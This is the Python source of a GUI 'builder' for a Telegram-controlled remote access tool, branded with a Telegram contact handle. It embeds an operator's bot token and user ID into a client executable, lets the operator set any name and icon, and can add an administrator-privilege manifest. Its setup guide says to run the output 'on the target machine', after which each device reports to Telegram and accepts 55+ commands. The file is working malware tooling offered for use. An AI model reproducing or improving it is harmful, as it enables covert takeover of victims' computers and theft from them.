# -*- coding: utf-8 -*-
"""
FARHAN ALI Builder () — cleaned + Telegram-only contact tab.
Append-config edition: copies client_template.exe, appends a config block
containing Bot Token + Admin User ID, optionally sets icon and UAC manifest.
"""

import os
import sys
import shutil
import threading
import ctypes
import webbrowser
import tkinter as tk
from tkinter import ttk, messagebox, filedialog
from tkinter import PhotoImage

# ---------------------------------------------------------------- config
TELEGRAM_URL = "https://t.me/FALOG143"

CFG_START_MARKER = b"farhan_CFG_START"
CFG_END_MARKER = b"farhan_CFG_END!"
CFG_FIELD_LEN = 100

COLORS = {
    "bg_dark": "#0a0a14",
    "bg_card": "#12121f",
    "bg_input": "#1a1a2e",
    "bg_hover": "#1e1e35",
    "accent": "#e94560",
    "accent_hover": "#ff5a7a",
    "accent_glow": "#e9456033",
    "success": "#4ade80",
    "info": "#60a5fa",
    "warning": "#fbbf24",
    "text": "#ffffff",
    "text_dim": "#8888aa",
    "text_muted": "#555570",
    "border": "#2a2a40",
    "tab_active": "#e94560",
    "tab_inactive": "#2a2a40",
}


def get_base_dir():
    if getattr(sys, "frozen", False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.abspath(__file__))


def get_bundled_dir():
    if getattr(sys, "frozen", False):
        return sys._MEIPASS
    return os.path.dirname(os.path.abspath(__file__))


# ---------------------------------------------------------------- builder
class BuilderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("FARHAN ALI Builder")
        self.root.geometry("620x780")
        self.root.configure(bg=COLORS["bg_dark"])
        self.root.resizable(False, False)

        self._hide_console()
        self._setup_icon_and_appid()
        self._center_window()

        self._build_header()
        self.current_tab = tk.StringVar(value="setup")
        self._build_tab_bar()

        self.content_frame = tk.Frame(self.root, bg=COLORS["bg_dark"])
        self.content_frame.pack(fill="both", expand=True, padx=25, pady=(0, 15))

        self.pages = {}
        self._build_setup_page()
        self._build_builder_page()
        self._build_contact_page()
        self._show_page("setup")

    # ------------------------------------------------------------ chrome
    def _hide_console(self):
        if sys.platform == "win32":
            try:
                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                if hwnd:
                    ctypes.windll.user32.ShowWindow(hwnd, 0)
            except Exception:
                pass

    def _setup_icon_and_appid(self):
        if sys.platform != "win32":
            return
        try:
            myappid = "farhan.builder.app." + str(
                int(ctypes.windll.kernel32.GetTickCount())
            )
            ctypes.windll.shell32.SetCurrentProcessExplicitAppUserModelID(myappid)

            bundled = get_bundled_dir()
            png_path = os.path.join(bundled, "icon.png")
            if os.path.exists(png_path):
                icon = PhotoImage(file=png_path)
                self.root.iconphoto(True, icon)
                self.root._icon = icon
            else:
                ico_path = os.path.join(bundled, "icon.ico")
                if os.path.exists(ico_path):
                    try:
                        self.root.iconbitmap(ico_path)
                    except Exception:
                        pass
        except Exception:
            pass

    def _center_window(self):
        self.root.update_idletasks()
        x = self.root.winfo_screenwidth() // 2 - 310
        y = self.root.winfo_screenheight() // 2 - 390
        self.root.geometry(f"620x780+{x}+{y}")

    def _build_header(self):
        hdr = tk.Frame(self.root, bg=COLORS["bg_dark"])
        hdr.pack(fill="x", padx=25, pady=(20, 0))

        title_frame = tk.Frame(hdr, bg=COLORS["bg_dark"])
        title_frame.pack(fill="x")

        tk.Label(
            title_frame,
            text="⚡",
            font=("Segoe UI", 24),
            bg=COLORS["bg_dark"],
            fg=COLORS["accent"],
        ).pack(side="left")

        title_text = tk.Frame(title_frame, bg=COLORS["bg_dark"])
        title_text.pack(side="left", padx=(8, 0))
        tk.Label(
            title_text,
            text="FARHAN ALI",
            font=("Segoe UI", 18, "bold"),
            bg=COLORS["bg_dark"],
            fg=COLORS["text"],
        ).pack(anchor="w")
        tk.Label(
            title_text,
            text="• @FALOG143",
            font=("Segoe UI", 9),
            bg=COLORS["bg_dark"],
            fg=COLORS["text_muted"],
        ).pack(anchor="w")

        tk.Label(
            title_frame,
            text=" v2.1 ",
            font=("Segoe UI", 8, "bold"),
            bg=COLORS["accent"],
            fg=COLORS["text"],
        ).pack(side="right", pady=(5, 0))

        tk.Frame(hdr, bg=COLORS["border"], height=1).pack(fill="x", pady=(12, 0))

    def _build_tab_bar(self):
        tab_frame = tk.Frame(self.root, bg=COLORS["bg_dark"])
        tab_frame.pack(fill="x", padx=25, pady=(12, 8))

        tabs = [
            ("📋  Setup Guide", "setup"),
            ("🔨  Builder", "builder"),
            ("📞  Contact", "contact"),
        ]
        self.tab_buttons = {}
        for text, name in tabs:
            btn = tk.Label(
                tab_frame,
                text=text,
                font=("Segoe UI", 10, "bold"),
                bg=COLORS["bg_dark"],
                fg=COLORS["text_dim"],
                padx=16,
                pady=6,
                cursor="hand2",
            )
            btn.pack(side="left", padx=(0, 4))
            btn.bind("<Button-1>", lambda e, n=name: self._switch_tab(n))
            self.tab_buttons[name] = btn

    def _switch_tab(self, name):
        self.current_tab.set(name)
        self._show_page(name)

    def _show_page(self, name):
        for page in self.pages.values():
            page.pack_forget()
        self.pages[name].pack(fill="both", expand=True)
        for tab_name, btn in self.tab_buttons.items():
            if tab_name == name:
                btn.config(fg=COLORS["accent"], bg=COLORS["bg_card"])
            else:
                btn.config(fg=COLORS["text_dim"], bg=COLORS["bg_dark"])

    # ------------------------------------------------------------ setup
    def _build_setup_page(self):
        page = tk.Frame(self.content_frame, bg=COLORS["bg_dark"])
        self.pages["setup"] = page

        canvas = tk.Canvas(page, bg=COLORS["bg_dark"], highlightthickness=0)
        scrollbar = ttk.Scrollbar(page, orient="vertical", command=canvas.yview)
        scroll_frame = tk.Frame(canvas, bg=COLORS["bg_dark"])
        scroll_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all")),
        )
        canvas.create_window((0, 0), window=scroll_frame, anchor="nw", width=555)
        canvas.configure(yscrollcommand=scrollbar.set)
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")

        def on_mousewheel(event):
            canvas.yview_scroll(int(-1 * (event.delta / 120)), "units")

        canvas.bind_all("<MouseWheel>", on_mousewheel)

        tk.Label(
            scroll_frame,
            text="Setup Guide",
            font=("Segoe UI", 16, "bold"),
            bg=COLORS["bg_dark"],
            fg=COLORS["text"],
        ).pack(anchor="w", pady=(5, 2))
        tk.Label(
            scroll_frame,
            text="Follow these steps to set up your Remote Admin Tool",
            font=("Segoe UI", 9),
            bg=COLORS["bg_dark"],
            fg=COLORS["text_muted"],
        ).pack(anchor="w", pady=(0, 15))

        steps = [
            {
                "num": "1",
                "title": "Create a Telegram Bot",
                "desc": (
                    "Open Telegram and search for @BotFather. Send /newbot and "
                    "follow the prompts. Give your bot a name and username."
                ),
                "tip": "💡 Save the Bot Token — you'll need it in the Builder tab.",
                "color": COLORS["info"],
            },
            {
                "num": "2",
                "title": "Get Your Bot Token",
                "desc": (
                    "After creating the bot, @BotFather will send you a token like:\n"
                    "8551779985:AAFxIsKFSSviwldBGhk-oeqRlYSrmIV-xxx\n\n"
                    "Copy this entire token."
                ),
                "tip": "⚠️ Keep this token secret! Anyone with it can control your bot.",
                "color": COLORS["warning"],
            },
            {
                "num": "3",
                "title": "Get Your User ID",
                "desc": (
                    "Search for @userinfobot on Telegram and start it.\n"
                    "It will instantly reply with your numeric User ID.\n\n"
                    "Alternatively, use @rawdatabot or @getmyid_bot."
                ),
                "tip": "💡 Your User ID is a number like 8310686102",
                "color": COLORS["info"],
            },
            {
                "num": "4",
                "title": "Build the Client Executable",
                "desc": (
                    "Go to the Builder tab, paste your Bot Token and User ID,\n"
                    "customize the name/icon, then click BUILD.\n\n"
                    "No Python or other tools needed — it's instant!"
                ),
                "tip": "⚡ Build takes just a few seconds. No setup required!",
                "color": COLORS["success"],
            },
            {
                "num": "5",
                "title": "Deploy & Connect",
                "desc": (
                    "Run the built .exe on the target machine. It will appear in "
                    "the system tray and auto-notify you on Telegram.\n\n"
                    "Send /help to see all 55+ commands!\n"
                    "Send /devices to see all connected machines."
                ),
                "tip": "🚀 The client will connect to your Telegram bot automatically.",
                "color": COLORS["accent"],
            },
        ]

        for step in steps:
            self._create_step_card(scroll_frame, step)

        tk.Frame(scroll_frame, bg=COLORS["bg_dark"], height=20).pack()

    def _create_step_card(self, parent, step):
        card = tk.Frame(
            parent,
            bg=COLORS["bg_card"],
            highlightthickness=1,
            highlightbackground=COLORS["border"],
        )
        card.pack(fill="x", pady=(0, 10))

        inner = tk.Frame(card, bg=COLORS["bg_card"])
        inner.pack(fill="x", padx=15, pady=12)

        top = tk.Frame(inner, bg=COLORS["bg_card"])
        top.pack(fill="x")

        tk.Label(
            top,
            text=f" {step['num']} ",
            font=("Segoe UI", 10, "bold"),
            bg=step["color"],
            fg=COLORS["text"],
        ).pack(side="left")
        tk.Label(
            top,
            text=f"  {step['title']}",
            font=("Segoe UI", 11, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text"],
        ).pack(side="left")

        tk.Label(
            inner,
            text=step["desc"],
            font=("Segoe UI", 9),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
            wraplength=500,
            justify="left",
            anchor="w",
        ).pack(fill="x", pady=(8, 0))

        if step.get("tip"):
            tip_frame = tk.Frame(inner, bg=COLORS["bg_input"])
            tip_frame.pack(fill="x", pady=(8, 0))
            tk.Label(
                tip_frame,
                text=step["tip"],
                font=("Segoe UI", 8),
                bg=COLORS["bg_input"],
                fg=step["color"],
                padx=8,
                pady=4,
                anchor="w",
            ).pack(fill="x")

    # ------------------------------------------------------------ builder
    def _build_builder_page(self):
        page = tk.Frame(self.content_frame, bg=COLORS["bg_dark"])
        self.pages["builder"] = page

        canvas = tk.Canvas(page, bg=COLORS["bg_dark"], highlightthickness=0)
        scrollbar = ttk.Scrollbar(page, orient="vertical", command=canvas.yview)
        scroll_inner = tk.Frame(canvas, bg=COLORS["bg_dark"])
        scroll_inner.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all")),
        )
        canvas.create_window((0, 0), window=scroll_inner, anchor="nw", width=555)
        canvas.configure(yscrollcommand=scrollbar.set)
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")

        def on_mousewheel(event):
            canvas.yview_scroll(int(-1 * (event.delta / 120)), "units")

        canvas.bind_all("<MouseWheel>", on_mousewheel)

        tk.Label(
            scroll_inner,
            text="Build Executable",
            font=("Segoe UI", 16, "bold"),
            bg=COLORS["bg_dark"],
            fg=COLORS["text"],
        ).pack(anchor="w", pady=(5, 2))
        tk.Label(
            scroll_inner,
            text="Enter your credentials, customize, and build — no Python needed!",
            font=("Segoe UI", 9),
            bg=COLORS["bg_dark"],
            fg=COLORS["text_muted"],
        ).pack(anchor="w", pady=(0, 15))

        form_card = tk.Frame(
            scroll_inner,
            bg=COLORS["bg_card"],
            highlightthickness=1,
            highlightbackground=COLORS["border"],
        )
        form_card.pack(fill="x")

        form = tk.Frame(form_card, bg=COLORS["bg_card"])
        form.pack(fill="x", padx=20, pady=18)

        token_lbl_frame = tk.Frame(form, bg=COLORS["bg_card"])
        token_lbl_frame.pack(fill="x")
        tk.Label(
            token_lbl_frame,
            text="🤖  Telegram Bot Token",
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
        ).pack(side="left")
        tk.Label(
            token_lbl_frame,
            text="from @BotFather",
            font=("Segoe UI", 8),
            bg=COLORS["bg_card"],
            fg=COLORS["text_muted"],
        ).pack(side="right")

        self.token_entry = tk.Entry(
            form,
            font=("Consolas", 11),
            bg=COLORS["bg_input"],
            fg=COLORS["text"],
            insertbackground=COLORS["text"],
            relief="flat",
            bd=10,
            selectbackground=COLORS["accent"],
        )
        self.token_entry.pack(fill="x", pady=(4, 16))
        self._add_placeholder(self.token_entry, "Paste your bot token here...")

        uid_lbl_frame = tk.Frame(form, bg=COLORS["bg_card"])
        uid_lbl_frame.pack(fill="x")
        tk.Label(
            uid_lbl_frame,
            text="👤  Admin Telegram User ID",
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
        ).pack(side="left")
        tk.Label(
            uid_lbl_frame,
            text="from @userinfobot",
            font=("Segoe UI", 8),
            bg=COLORS["bg_card"],
            fg=COLORS["text_muted"],
        ).pack(side="right")

        self.userid_entry = tk.Entry(
            form,
            font=("Consolas", 11),
            bg=COLORS["bg_input"],
            fg=COLORS["text"],
            insertbackground=COLORS["text"],
            relief="flat",
            bd=10,
            selectbackground=COLORS["accent"],
        )
        self.userid_entry.pack(fill="x", pady=(4, 12))
        self._add_placeholder(self.userid_entry, "Enter your numeric user ID...")

        tk.Frame(form, bg=COLORS["border"], height=1).pack(fill="x", pady=(5, 12))

        tk.Label(
            form,
            text="🎨  Customization",
            font=("Segoe UI", 11, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text"],
        ).pack(anchor="w", pady=(0, 10))

        name_lbl_frame = tk.Frame(form, bg=COLORS["bg_card"])
        name_lbl_frame.pack(fill="x")
        tk.Label(
            name_lbl_frame,
            text="📛  Executable Name",
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
        ).pack(side="left")
        tk.Label(
            name_lbl_frame,
            text=".exe added automatically",
            font=("Segoe UI", 8),
            bg=COLORS["bg_card"],
            fg=COLORS["text_muted"],
        ).pack(side="right")

        self.exename_entry = tk.Entry(
            form,
            font=("Consolas", 11),
            bg=COLORS["bg_input"],
            fg=COLORS["text"],
            insertbackground=COLORS["text"],
            relief="flat",
            bd=10,
            selectbackground=COLORS["accent"],
        )
        self.exename_entry.pack(fill="x", pady=(4, 12))
        self._add_placeholder(self.exename_entry, "RemoteAdmin")

        icon_lbl_frame = tk.Frame(form, bg=COLORS["bg_card"])
        icon_lbl_frame.pack(fill="x")
        tk.Label(
            icon_lbl_frame,
            text="🖼️  Custom Icon",
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
        ).pack(side="left")
        tk.Label(
            icon_lbl_frame,
            text=".ico files only",
            font=("Segoe UI", 8),
            bg=COLORS["bg_card"],
            fg=COLORS["text_muted"],
        ).pack(side="right")

        icon_row = tk.Frame(form, bg=COLORS["bg_card"])
        icon_row.pack(fill="x", pady=(4, 12))

        self.icon_path_var = tk.StringVar(value="")
        self.icon_entry = tk.Entry(
            icon_row,
            font=("Consolas", 10),
            bg=COLORS["bg_input"],
            fg=COLORS["text"],
            insertbackground=COLORS["text"],
            relief="flat",
            bd=8,
            selectbackground=COLORS["accent"],
            textvariable=self.icon_path_var,
            state="readonly",
        )
        self.icon_entry.pack(side="left", fill="x", expand=True, padx=(0, 8))

        browse_btn = tk.Button(
            icon_row,
            text="📂 Browse",
            font=("Segoe UI", 9, "bold"),
            bg=COLORS["bg_input"],
            fg=COLORS["text_dim"],
            activebackground=COLORS["bg_hover"],
            activeforeground=COLORS["text"],
            relief="flat",
            bd=0,
            cursor="hand2",
            command=self._browse_icon,
            padx=12,
            pady=6,
        )
        browse_btn.pack(side="right")

        clear_icon_btn = tk.Button(
            icon_row,
            text="✕",
            font=("Segoe UI", 9, "bold"),
            bg=COLORS["bg_input"],
            fg=COLORS["text_dim"],
            activebackground=COLORS["accent"],
            activeforeground=COLORS["text"],
            relief="flat",
            bd=0,
            cursor="hand2",
            command=self._clear_icon,
            padx=10,
            pady=6,
        )
        clear_icon_btn.pack(side="right", padx=(0, 4))

        self.admin_var = tk.BooleanVar(value=True)
        admin_frame = tk.Frame(form, bg=COLORS["bg_card"])
        admin_frame.pack(fill="x", pady=(0, 15))

        admin_cb = tk.Checkbutton(
            admin_frame,
            text="  🛡️  Run as Administrator (auto UAC prompt)",
            variable=self.admin_var,
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
            activebackground=COLORS["bg_card"],
            activeforeground=COLORS["text"],
            selectcolor=COLORS["bg_input"],
            cursor="hand2",
        )
        admin_cb.pack(anchor="w")
        tk.Label(
            admin_frame,
            text="        When enabled, Windows will always show a UAC elevation prompt",
            font=("Segoe UI", 8),
            bg=COLORS["bg_card"],
            fg=COLORS["text_muted"],
        ).pack(anchor="w")

        tk.Frame(form, bg=COLORS["border"], height=1).pack(fill="x", pady=(0, 15))

        self.build_btn = tk.Button(
            form,
            text="⚡  BUILD EXECUTABLE",
            font=("Segoe UI", 13, "bold"),
            bg=COLORS["accent"],
            fg=COLORS["text"],
            activebackground=COLORS["accent_hover"],
            activeforeground=COLORS["text"],
            relief="flat",
            bd=0,
            cursor="hand2",
            command=self.start_build,
            height=2,
        )
        self.build_btn.pack(fill="x")
        self.build_btn.bind(
            "<Enter>", lambda e: self.build_btn.config(bg=COLORS["accent_hover"])
        )
        self.build_btn.bind(
            "<Leave>", lambda e: self.build_btn.config(bg=COLORS["accent"])
        )

        self.status_frame = tk.Frame(scroll_inner, bg=COLORS["bg_dark"])
        self.status_frame.pack(fill="x", pady=(15, 0))

        self.status_var = tk.StringVar(value="Ready — Enter your details above")
        self.status_label = tk.Label(
            self.status_frame,
            textvariable=self.status_var,
            font=("Segoe UI", 9),
            bg=COLORS["bg_dark"],
            fg=COLORS["text_muted"],
            wraplength=540,
            justify="center",
        )
        self.status_label.pack()

        style = ttk.Style()
        try:
            style.theme_use("default")
        except Exception:
            pass
        style.configure(
            "red.Horizontal.TProgressbar",
            troughcolor=COLORS["bg_input"],
            background=COLORS["accent"],
            darkcolor=COLORS["accent"],
            lightcolor=COLORS["accent_hover"],
        )
        self.progress = ttk.Progressbar(
            self.status_frame,
            mode="indeterminate",
            length=540,
            style="red.Horizontal.TProgressbar",
        )

        info_card = tk.Frame(scroll_inner, bg=COLORS["bg_input"])
        info_card.pack(fill="x", pady=(15, 0))
        info_inner = tk.Frame(info_card, bg=COLORS["bg_input"])
        info_inner.pack(fill="x", padx=12, pady=8)
        tk.Label(
            info_inner,
            text=(
                "📌 The built .exe will be saved in the /output folder\n"
                "📌 No Python or other tools needed — works on any PC!\n"
                "📌 .ico icon must be a valid Windows icon file\n"
                "📌 Each device auto-notifies you when it comes online"
            ),
            font=("Segoe UI", 8),
            bg=COLORS["bg_input"],
            fg=COLORS["text_muted"],
            justify="left",
            anchor="w",
        ).pack(anchor="w")

        tk.Frame(scroll_inner, bg=COLORS["bg_dark"], height=15).pack()

    # ------------------------------------------------------------ placeholder
    def _add_placeholder(self, entry, placeholder):
        entry._placeholder = placeholder
        entry._has_placeholder = True
        entry.insert(0, placeholder)
        entry.config(fg=COLORS["text_muted"])

        def on_focus_in(_e):
            if entry._has_placeholder:
                entry.delete(0, "end")
                entry.config(fg=COLORS["text"])
                entry._has_placeholder = False

        def on_focus_out(_e):
            if not entry.get():
                entry.insert(0, placeholder)
                entry.config(fg=COLORS["text_muted"])
                entry._has_placeholder = True

        entry.bind("<FocusIn>", on_focus_in)
        entry.bind("<FocusOut>", on_focus_out)

    def _get_entry_value(self, entry):
        if getattr(entry, "_has_placeholder", False):
            return ""
        return entry.get().strip()

    def _browse_icon(self):
        filepath = filedialog.askopenfilename(
            title="Select Icon File",
            filetypes=[("Icon files", "*.ico"), ("All files", "*.*")],
            initialdir=get_base_dir(),
        )
        if filepath:
            self.icon_path_var.set(filepath)

    def _clear_icon(self):
        self.icon_path_var.set("")

    # ------------------------------------------------------------ contact page
    def _open_url(self, url):
        try:
            webbrowser.open(url)
        except Exception as e:
            messagebox.showerror("Open Link", f"Could not open link:\n{url}\n\n{e}")

    def _build_contact_page(self):
        page = tk.Frame(self.content_frame, bg=COLORS["bg_dark"])
        self.pages["contact"] = page

        tk.Label(
            page,
            text="Contact & Support",
            font=("Segoe UI", 16, "bold"),
            bg=COLORS["bg_dark"],
            fg=COLORS["text"],
        ).pack(anchor="w", pady=(5, 2))
        tk.Label(
            page,
            text="Questions, updates, or support — reach out on Telegram.",
            font=("Segoe UI", 9),
            bg=COLORS["bg_dark"],
            fg=COLORS["text_muted"],
            wraplength=540,
            justify="left",
        ).pack(anchor="w", pady=(0, 18))

        promo_card = tk.Frame(
            page,
            bg=COLORS["bg_card"],
            highlightthickness=1,
            highlightbackground=COLORS["border"],
        )
        promo_card.pack(fill="x")

        promo_inner = tk.Frame(promo_card, bg=COLORS["bg_card"])
        promo_inner.pack(fill="x", padx=20, pady=20)

        tk.Label(
            promo_inner,
            text="✈️",
            font=("Segoe UI", 36),
            bg=COLORS["bg_card"],
            fg=COLORS["info"],
        ).pack(pady=(0, 5))
        tk.Label(
            promo_inner,
            text="@FALOG143",
            font=("Segoe UI", 15, "bold"),
            bg=COLORS["bg_card"],
            fg=COLORS["text"],
        ).pack()
        tk.Label(
            promo_inner,
            text="Join the Telegram channel for tools, updates, and support.",
            font=("Segoe UI", 9),
            bg=COLORS["bg_card"],
            fg=COLORS["text_dim"],
            justify="center",
            wraplength=480,
        ).pack(pady=(6, 12))

        btn = tk.Button(
            promo_inner,
            text="✈️  Open Telegram — @FALOG143",
            font=("Segoe UI", 10, "bold"),
            bg=COLORS["info"],
            fg=COLORS["text"],
            activebackground="#3b82f6",
            activeforeground=COLORS["text"],
            relief="flat",
            bd=0,
            cursor="hand2",
            command=lambda: self._open_url(TELEGRAM_URL),
            padx=14,
            pady=9,
        )
        btn.pack(fill="x", pady=(8, 0))

        footer = tk.Frame(page, bg=COLORS["bg_input"])
        footer.pack(fill="x", pady=(15, 0))
        tk.Label(
            footer,
            text="FARHAN ALI",
            font=("Segoe UI", 9),
            bg=COLORS["bg_input"],
            fg=COLORS["text_dim"],
            justify="center",
            pady=10,
        ).pack()

    # ------------------------------------------------------------ status
    def set_status(self, text, color=None):
        if color is None:
            color = COLORS["text_muted"]
        self.status_var.set(text)
        self.status_label.configure(fg=color)
        self.root.update_idletasks()

    # ------------------------------------------------------------ build
    def start_build(self):
        token = self._get_entry_value(self.token_entry)
        userid = self._get_entry_value(self.userid_entry)
        exe_name = self._get_entry_value(self.exename_entry) or "RemoteAdmin"
        icon_path = self.icon_path_var.get().strip()
        run_as_admin = self.admin_var.get()

        if not token:
            messagebox.showwarning(
                "Missing",
                "Please enter a Bot Token.\n\nGet one from @BotFather on Telegram.",
            )
            return
        if not userid:
            messagebox.showwarning(
                "Missing",
                "Please enter your Admin User ID.\n\nGet it from @userinfobot on Telegram.",
            )
            return
        if not userid.isdigit():
            messagebox.showwarning(
                "Invalid",
                "User ID must be a number.\n\nGet your numeric ID from @userinfobot on Telegram.",
            )
            return
        if len(token) > CFG_FIELD_LEN - 1:
            messagebox.showwarning(
                "Invalid",
                f"Bot token is too long ({len(token)} chars).\n"
                f"Maximum is {CFG_FIELD_LEN - 1} characters.\n\n"
                "Make sure you copied the correct token from @BotFather.",
            )
            return
        if len(userid) > CFG_FIELD_LEN - 1:
            messagebox.showwarning(
                "Invalid", f"User ID is too long ({len(userid)} chars)."
            )
            return

        exe_name = exe_name.replace(".exe", "").strip()
        exe_name = "".join(c for c in exe_name if c.isalnum() or c in "-_ ")
        if not exe_name:
            exe_name = "RemoteAdmin"

        if icon_path and not os.path.exists(icon_path):
            messagebox.showwarning("Invalid", f"Icon file not found:\n{icon_path}")
            return
        if icon_path and not icon_path.lower().endswith(".ico"):
            messagebox.showwarning(
                "Invalid",
                "Icon file must be a .ico file.\n\nConvert your image to .ico format first.",
            )
            return

        self.build_btn.config(
            state="disabled", text="⏳  BUILDING...", bg=COLORS["text_muted"]
        )
        self.progress.pack(pady=(10, 0))
        self.progress.start(10)

        threading.Thread(
            target=self.build,
            args=(token, userid, exe_name, icon_path, run_as_admin),
            daemon=True,
        ).start()

    def build(self, token, userid, exe_name="RemoteAdmin", icon_path="", run_as_admin=True):
        try:
            self.set_status("📝 Preparing build...", COLORS["info"])
            base_dir = get_base_dir()
            bundled_dir = get_bundled_dir()

            template_path = os.path.join(bundled_dir, "client_template.exe")
            if not os.path.exists(template_path):
                template_path = os.path.join(
                    bundled_dir, "template", "client_template.exe"
                )
            if not os.path.exists(template_path):
                raise FileNotFoundError(
                    "client_template.exe not found!\n\n"
                    "Run prebuild.py first to create the template."
                )

            self.set_status("🔧 Embedding credentials into executable...", COLORS["info"])
            output_dir = os.path.join(base_dir, "output")
            os.makedirs(output_dir, exist_ok=True)
            output_path = os.path.join(output_dir, f"{exe_name}.exe")

            shutil.copy2(template_path, output_path)

            token_bytes = token.encode("utf-8")
            token_padded = token_bytes + b"\x00" * (CFG_FIELD_LEN - len(token_bytes))
            userid_bytes = userid.encode("utf-8")
            userid_padded = userid_bytes + b"\x00" * (CFG_FIELD_LEN - len(userid_bytes))
            config_block = CFG_START_MARKER + token_padded + userid_padded + CFG_END_MARKER

            self.set_status(f"💾 Saving {exe_name}.exe...", COLORS["info"])
            with open(output_path, "ab") as f:
                f.write(config_block)

            if icon_path and os.path.exists(icon_path):
                self.set_status("🖼️ Applying custom icon...", COLORS["info"])
                self._replace_icon(output_path, icon_path)

            if run_as_admin:
                self.set_status("🛡️ Embedding admin manifest...", COLORS["info"])
                self._embed_uac_manifest(output_path)

            size_mb = os.path.getsize(output_path) / 1048576
            admin_note = "\n🛡️ Will auto-request admin privileges" if run_as_admin else ""
            icon_note = "\n🖼️ Custom icon applied" if icon_path else ""

            self._finish_success(
                f"✅ Build successful! ({size_mb:.1f} MB)\n{output_path}",
                f"✅ Build complete!\n\nExecutable:\n{output_path}\n"
                f"Size: {size_mb:.1f} MB{admin_note}{icon_note}\n\n"
                "Send /start in your Telegram bot to connect.",
            )
        except FileNotFoundError as e:
            self._finish_failure(str(e))
        except Exception as e:
            self._finish_failure(str(e))

    def _finish_success(self, status_text, msgbox_text):
        self.root.after(0, lambda: self._do_finish_success(status_text, msgbox_text))

    def _do_finish_success(self, status_text, msgbox_text):
        self.progress.stop()
        self.progress.pack_forget()
        self.set_status(status_text, COLORS["success"])
        messagebox.showinfo("Success", msgbox_text)
        self.build_btn.config(
            state="normal", text="⚡  BUILD EXECUTABLE", bg=COLORS["accent"]
        )

    def _finish_failure(self, message):
        self.root.after(0, lambda: self._do_finish_failure(message))

    def _do_finish_failure(self, message):
        self.progress.stop()
        self.progress.pack_forget()
        self.set_status(f"❌ {message}", COLORS["accent"])
        messagebox.showerror("Build Failed", message)
        self.build_btn.config(
            state="normal", text="⚡  BUILD EXECUTABLE", bg=COLORS["accent"]
        )

    # ------------------------------------------------------------ icon replace
    def _replace_icon(self, exe_path, icon_path):
        if sys.platform != "win32":
            return
        try:
            with open(icon_path, "rb") as f:
                ico_data = f.read()
            if len(ico_data) < 6:
                return

            count = int.from_bytes(ico_data[4:6], "little")
            if count == 0:
                return

            entry_offset = 6
            if len(ico_data) < entry_offset + 16:
                return
            img_size = int.from_bytes(
                ico_data[entry_offset + 8 : entry_offset + 12], "little"
            )
            img_offset = int.from_bytes(
                ico_data[entry_offset + 12 : entry_offset + 16], "little"
            )
            img_data = ico_data[img_offset : img_offset + img_size]

            grp_header = ico_data[0:4] + count.to_bytes(2, "little")
            grp_entry = (
                ico_data[entry_offset : entry_offset + 12] + (1).to_bytes(2, "little")
            )
            grp_data = grp_header + grp_entry

            BeginUpdateResource = ctypes.windll.kernel32.BeginUpdateResourceW
            UpdateResource = ctypes.windll.kernel32.UpdateResourceW
            EndUpdateResource = ctypes.windll.kernel32.EndUpdateResourceW

            handle = BeginUpdateResource(exe_path, False)
            if not handle:
                return

            RT_ICON = 3
            RT_GROUP_ICON = 14
            LANG_NEUTRAL = 0

            UpdateResource(handle, RT_ICON, 1, LANG_NEUTRAL, img_data, len(img_data))
            UpdateResource(handle, RT_GROUP_ICON, 1, LANG_NEUTRAL, grp_data, len(grp_data))
            EndUpdateResource(handle, False)
        except Exception:
            return

    # ------------------------------------------------------------ UAC manifest
    def _embed_uac_manifest(self, exe_path):
        if sys.platform != "win32":
            return
        try:
            manifest = (
                b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
                b'<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">\n'
                b'  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">\n'
                b'    <security>\n'
                b'      <requestedPrivileges>\n'
                b'        <requestedExecutionLevel level="requireAdministrator" uiAccess="false"/>\n'
                b'      </requestedPrivileges>\n'
                b'    </security>\n'
                b'  </trustInfo>\n'
                b'</assembly>'
            )

            BeginUpdateResource = ctypes.windll.kernel32.BeginUpdateResourceW
            UpdateResource = ctypes.windll.kernel32.UpdateResourceW
            EndUpdateResource = ctypes.windll.kernel32.EndUpdateResourceW

            handle = BeginUpdateResource(exe_path, False)
            if not handle:
                return

            RT_MANIFEST = 24
            CREATEPROCESS_MANIFEST_RESOURCE_ID = 1
            LANG_NEUTRAL = 0

            UpdateResource(
                handle,
                RT_MANIFEST,
                CREATEPROCESS_MANIFEST_RESOURCE_ID,
                LANG_NEUTRAL,
                manifest,
                len(manifest),
            )
            EndUpdateResource(handle, False)
        except Exception:
            return

    def run(self):
        self.root.mainloop()


if __name__ == "__main__":
    app = BuilderApp()
    app.run()
